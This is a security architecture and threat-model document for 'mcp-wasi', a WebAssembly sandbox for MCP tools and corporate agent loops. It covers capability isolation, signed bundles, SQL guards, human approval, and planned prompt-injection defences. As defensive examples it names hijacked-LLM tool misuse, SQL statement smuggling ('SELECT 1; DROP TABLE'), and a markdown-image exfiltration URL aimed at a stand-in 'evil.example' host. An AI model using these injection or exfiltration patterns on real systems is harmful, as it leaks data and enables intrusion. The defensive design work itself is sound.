# Security Architecture & Threat Model

`mcp-wasi` is a minimal-attack-surface WebAssembly/WASI (`wasip1`) execution plane for MCP tools and isolated corporate agent loops. It enforces capability isolation, credential boundaries, protocol-level authorization, and structured audit visibility **outside the LLM** — designed for EDR-managed endpoints, air-gapped networks, and restricted Kubernetes clusters where ambient-authority tool processes are unacceptable.

---

## 1. Why Ambient-Authority MCP Fails in Corporate Perimeters

Typical MCP deployments launch local Node.js (`npx`), Python (`uvx`), or shell-wrapped servers directly under the user or service account. Those processes inherit ambient host authority:

- read/write access to `~/.ssh`, `~/.aws`, local files, and process environment variables
- unrestricted outbound sockets, DNS, and `fork`/`execve`
- unpinned third-party dependency trees from npm or PyPI

In isolated corporate environments — especially when running smaller local models (for example, Qwen-class models) rather than only frontier models — relying on model compliance alone does not bound blast radius.

### What WASIP1 Eliminates by Construction

- **No ambient authority:** a WASI guest has zero access to host files, processes, environment variables, or network until the host explicitly grants a scoped capability in `policy.yaml`.
- **No raw sockets or `fork`/`exec`:** every outbound HTTP request traverses the host HTTP Bridge (`http.allowed_domains`, cross-host redirect header stripping, Zero-Exposure secret injection).
- **Bounded resources, single static binary:** memory (`max_memory_mb`), execution timeout (`call_timeout`), and `os.Root`-confined workspace quotas run inside `wazero` with no Docker daemon required.

### Honest WASIP1 Trade-Offs

- **No native TCP / binary DB wire drivers inside guests:** HTTP/REST APIs (Snowflake SQL REST v2, Confluence, Jira, GitLab, Slack) fit cleanly; binary wire protocols (such as native PostgreSQL wire protocol) require host adapters or HTTP proxies.
- **No CGo and tight constraints on heavy generated parsers:** modules favor pure-Go, C, or Rust WASI builds with bounded memory footprints.
- **Synchronous guest I/O:** concurrency, connection pooling, and warm instance pools (`Warm Instance Pool`) are orchestrated on the host.

### Where WASIP1 Alone Stops

WASIP1 stops a **buggy, compromised, or supply-chain-tampered tool** from escaping its sandbox or leaking credentials out-of-band. It does **not** stop a **hijacked LLM** from calling a legitimately allowed MCP tool (`slack_post_message`, `DELETE FROM ...`) inside its permitted domain. That is why `mcp-wasi` pairs the Execution Plane with a Protocol Plane and defines an Agent-Loop architecture on top.

---

## 2. Three-Tier Defense-in-Depth Architecture

| Tier | Protects Against | Status | Key Components |
|---|---|---|---|
| **Tier 1: Runtime / Execution Plane** | Compromised/buggy tools, supply-chain tampering, RCE, credential theft from memory, out-of-band exfiltration | **Implemented** | `wazero` (`wasip1`), Ed25519 `.mcpw`/`.mcpwm` signing, `wasmlint`, Capability Diff, Zero-Exposure HTTP Bridge, `os.Root` Artifact Spill, Zero-Network [`quickjs-mcpw`](https://github.com/ikozinov/quickjs-mcpw) |
| **Tier 2: Protocol Plane** | Hijacked or hallucinating LLM calling legitimately allowed in-band tools (Excessive Agency, SQL injection, weak-model mistakes) | **Implemented (+ primitives)** | `Tool Scopes` (`ro`/`rw`/`full`, `--read-only`), `mw-sqlguard-{snowflake,pg,mongo}`, Async HITL (`PendingApproval` + `ApprovalGrant`), `builtin: kill_switch`, `mw-dry-run`, DLP `[REDACTED]`, `AuditSink`; *primitives:* monotonic `taints`, `MutatedContent`, `StateStore` |
| **Tier 3: Corporate Agent-Loop Layer** | Indirect Prompt Injection entering model context, passive UI-rendering leaks, excessive HITL friction, loop exhaustion | **Planned / host-loop patterns** | Blind Data Passing (builds on existing Artifact Spill + `quickjs-mcpw`), Quarantined Reader, Parameter Provenance, One-Way Capability Ratchet, UI Output Guard, Egress Bandwidth Caps |

---

## 3. Tier 1 — Runtime / Execution Plane (Implemented)

- **Company-Wide Supply-Chain Trust (Ed25519-Signed Bundles & Capability Diff):** `.mcpw` (tool) and `.mcpwm` (middleware) archives carry `manifest.yaml`, `manifest.sig`, `module.wasm`, and (for middlewares) optional signed `config.json`.
  - *Separation of duties:* Platform/InfoSec teams build and sign bundles in CI and distribute them via internal OCI registries (Harbor, Nexus, Artifactory, GHCR). Endpoints and Kubernetes pods store only `trusted_keys` (a `key_id` map supporting multi-key verification and rotation) and `policy.yaml`, rejecting unsigned or locally modified artifacts.
  - *Signed guard rules:* `config.json` inside `.mcpwm` is hashed and covered by `manifest.sig`, preventing silent tampering with the signed middleware archive (host-side `policy.yaml`, which is part of the host TCB, can still explicitly override step settings via `MergeConfigs`).
  - *No silent privilege escalation:* signature, SHA-256, `wasmlint` ABI/import checks, and `Capability Diff` against `policy.yaml` run **before** any Wasm executes (and remotely via `mcp-wasi inspect` / `verify` before pulling from OCI).
  - *Safe fleet rollouts:* atomic `mcp-wasi pull` triggers in-place hot-swap with `keep-previous` rollback on any validation or runtime initialization failure.
- **Strict Zero I/O Middlewares:** `wasmlint.CheckMiddleware` restricts `.mcpwm` `mcpwasi.*` host imports strictly to `mcpwasi.log` and forbids `wasi_snapshot_preview1.sock_*` (with zero WASI filesystem mounts or environment variables exposed in `wazero` — no HTTP, no config/secret access, no FS I/O).
- **Zero-Exposure Secrets & Host HTTP Bridge:** secrets (`expose_to_guest: false` by default) never enter Wasm linear memory. The host injects `Authorization` headers strictly for `auth_profiles.<name>.allowed_domains`, blocks disallowed domains, and strips auth headers on cross-host redirects (`301`/`302`/`303`/`307`/`308`).
- **Workspace Isolation (`os.Root` Artifact Spill):** network-capable tool modules run without `rw` filesystem mounts; host-side spill writes scrubbed artifacts atomically (`0600`) under `${WORK_DIR}/.artifacts/<session>/...`, exposing only POSIX `guest_prefix` (`/work/.artifacts/...`) to the agent.
- **Zero-Network Compute ([`quickjs-mcpw`](https://github.com/ikozinov/quickjs-mcpw)):** ephemeral per-call ES2023+ QuickJS sandbox whose `module.wasm` physically omits `mcpwasi.http_request` and `sock_*` imports (verified statically in `quickjs-mcpw`'s import test; `wasmlint.Check` bans `sock_*` and unknown host imports, while `Capability Diff` + empty `http.allowed_domains` deny HTTP on the host), enabling local filtering and aggregation of untrusted/large artifacts without any network egress path.

---

## 4. Tier 2 — Protocol Plane (Implemented + Runtime Primitives)

- **Tool Scopes (Least Privilege by Default):** every tool declares OAuth/RBAC `scopes` in `guest.ToolSpec.Scopes` and `manifest.yaml`. `defaults.tools.mode` is `"ro"` (`["read", "*:read"]`). CLI `--read-only` monotonically narrows all modules, and host-computed `ToolAnnotations` (`readOnlyHint`, `destructiveHint`) cannot be weakened by guests or middlewares.
- **Dialect AST Guards (`mw-sqlguard-*`):**
  - `mw-sqlguard-snowflake.mcpwm` (`bytebase/omni/snowflake`)
  - `mw-sqlguard-pg.mcpwm` (`bytebase/omni/pg`)
  - `mw-sqlguard-mongo.mcpwm` (pure `encoding/json` pipeline inspection)
  - Combines a pre-parse lexical ambiguity gate with native AST allowlists to block multi-statement smuggling (`SELECT 1; DROP TABLE ...`), comment-obfuscated writes (`/* read-only */ DELETE ...`), and unsafe commands (`COPY INTO ...`).
- **Host-Enforced Middleware Attestation:** dual-mode tools like `snowflake-mcp`'s `execute_query` verify `req.HasFailClosedPreCallMiddleware("mw-sqlguard-snowflake")` populated by the host from signed `manifest.Name`, failing closed even on `SELECT 1` if misconfigured in `ro` mode without the guard.
- **Restart-Safe Async HITL:** `require_approval` produces a `PendingApproval` checkpoint; resuming requires an `ApprovalGrant` bound to `tool`, `step_instance_id`, `step_fingerprint`, and canonical `args_sha256`. Any post-approval argument modification fails closed.
- **Emergency `kill_switch` & `mw-dry-run`:** built-in `kill_switch` (`read_only: true`) blocks matched mutating/egress calls even when granted in module scopes; `mw-dry-run` short-circuits calls with a structured execution plan.
- **DLP Scrubber:** registered secrets (raw, base64, and URL-encoded forms) echoed in upstream responses or errors are replaced with `[REDACTED]` before reaching the agent.
- **Uniform Onion Audit Trail (`AuditSink`):** every call entering an active middleware pipeline — including short-circuited outcomes (`deny`, `respond`, `approval_required`, `approval_rejected`, `approval_pending`, `mw_error`) — unwinds through `post_call` on outer entered middlewares and emits a structured `AuditEvent` with `CallOrigin`, active `Taints`, and merged middleware `Tags` (tools hidden by `Tool Scopes` fail closed earlier at the catalog boundary).
- **Host Runtime Primitives for Custom `.mcpwm` Guards:** Middleware ABI v1 exposes append-only per-session `taints` (`Namespaced StateStore`) and `MutatedContent` response rewriting so operators can build and sign custom information-flow or content-fencing middlewares. No pre-bundled taint guard ships in this repository today.

---

## 5. Tier 3 — Corporate Agent-Loop Patterns (Planned / Roadmap)

The following six patterns are **not built into `mcp-wasi` today**; they represent the natural control layer for an embedding corporate agent loop built on top of `pkg/engine`:

1. **Blind Data Passing (Opaque `/work` Handles) — *Foundation Ready, Flow Matrix Planned***
   - *Foundation already implemented:* `mcp-wasi` Artifact Spill writes sensitive results directly into `/work/.artifacts/...`, and `quickjs-mcpw` processes them with zero network access.
   - *Planned extension:* return only an opaque descriptor (`artifact://h_9f8a`) plus column schema to the LLM, while the host enforces a confidentiality flow matrix (e.g. `artifact[confidential]` allowed into `quickjs` and internal reporting, denied to external messaging).
2. **Quarantined Reader + Strict Schema Bottleneck (Dual-LLM / CaMeL Pattern) — *Planned***
   - Pass untrusted text (emails, external tickets, web pages) only to a dedicated no-tools model invocation constrained to strict Structured Output (enums, numbers, booleans, dates — no free-form instruction-bearing text). Feed only the validated JSON to the privileged agent loop.
3. **Parameter Provenance — *Planned***
   - Track whether critical tool arguments (`channel`, `recipient`, `table`, `url`, `repo`) originated from the trusted user prompt / static config or first appeared inside an untrusted tool response. Auto-allow trusted values and gate untrusted-derived targets with `deny` or `require_approval`, sharply cutting HITL alert fatigue.
4. **One-Way Capability Ratchet (Agents Rule of Two) — *Planned***
   - Enforce an irreversible per-session downgrade directly inside `pkg/engine`: once a session invokes a tool tagged `untrusted`, physically remove write/egress tools (or clamp the session to `--read-only`) for the remainder of the session.
5. **UI Output Link & Markdown Image Guard — *Planned***
   - Strip external Markdown images (`![chart](https://evil.example/leak?d=...)`) and non-allowlisted links from final assistant replies to close passive client-rendering exfiltration when Slack, browsers, or chat clients auto-fetch embedded URLs.
6. **Egress Bandwidth & Blast-Radius Caps — *Planned***
   - Enforce host budgets per session: maximum outbound bytes after reading confidential sources, maximum mutating calls per session, row-change thresholds, and mandatory `idempotency_key` tracking against agent loops.

---

## 6. End-to-End Runtime Flow

```mermaid
flowchart LR
    LLM["LLM Agent<br/>(Untrusted Reasoning)"] -->|"Proposed tool call"| Scope["Protocol Plane<br/>Tool Scopes (ro/rw/full, --read-only)"]
    Scope --> Pre["Onion pre_call Pipeline<br/>(mw-sqlguard, kill_switch, mw-dry-run)"]
    Pre -->|"deny"| Blocked["Blocked + Audit Event"]
    Pre -->|"require_approval"| HITL["Async HITL<br/>(PendingApproval + ArgsSHA256)"]
    Pre -->|"continue"| Exec["Execution Plane<br/>Signed .mcpw Tool (wazero WASIP1)"]
    HITL -->|"valid grant"| Exec
    Exec --> Bridge["Host HTTP Bridge + DLP<br/>(allowlist, redirect strip, [REDACTED])"]
    Bridge --> Up["Allowed Upstream API<br/>(or Zero-Network quickjs-mcpw)"]
    Up --> Audit["Structured AuditSink"]
    Blocked --> Audit
    HITL --> Audit
```

---

## 7. Non-Goals & Honest Threat Boundaries

1. **Prose Accuracy / Phishing in Chat Replies:** `mcp-wasi` secures tool execution, credentials, and network egress — not the truthfulness of natural-language summaries produced by the LLM after reading untrusted content.
2. **Exact-Substring DLP Limits:** the host DLP scrubber matches raw, base64, and URL-encoded forms of registered secrets. If an upstream or guest transforms a secret (e.g. Markdown escaping `_` to `\_`), exact-substring matching will not catch the transformed copy.
3. **No Pre-Bundled Taint Guard:** cross-turn taint/egress policies require authoring and signing a custom `.mcpwm` guard using the existing Middleware ABI v1 `taints` primitive.
4. **Trusted Computing Base (TCB):** the Go host binary (`mcp-wasi` or embedding application), `policy.yaml`, and trusted Ed25519 signing keys are inside the TCB.
5. **Compromised Allowlisted Upstream Services:** if `http.allowed_domains` permits a compromised SaaS endpoint, a tool with matching scopes can still communicate with that specific allowed domain (without cross-domain redirects or raw token access).
6. **In-Process `HostModule`s:** native Go `HostModule`s embedded via `pkg/engine` share the host address space (unlike `.mcpw` WASI guests), though they remain governed by `Tool Scopes` and the Onion Middleware Pipeline.

---

## 8. Related Documentation & Reproducible Evaluation

- OWASP LLM01 / *Lethal Trifecta* analysis & full evaluation walkthrough: [docs/prompt-injection-defense.md](./prompt-injection-defense.md)
- Self-contained evaluation (6 attacks + 4 legitimate controls, 0 false positives, plain Go `1.27+`, auto-compiles its 4 Wasm modules if `dist/` is absent):
  ```bash
  go test -v -run TestSecurityEval ./tests/e2e/...
  ```
- Full E2E suite (all 3 `mw-sqlguard` dialects — `snowflake`, `pg`, `mongo` — scopes, redirect stripping, artifact spill; builds `bin/mcp-wasi` and `dist/` fixtures first):
  ```bash
  task test-e2e
  ```
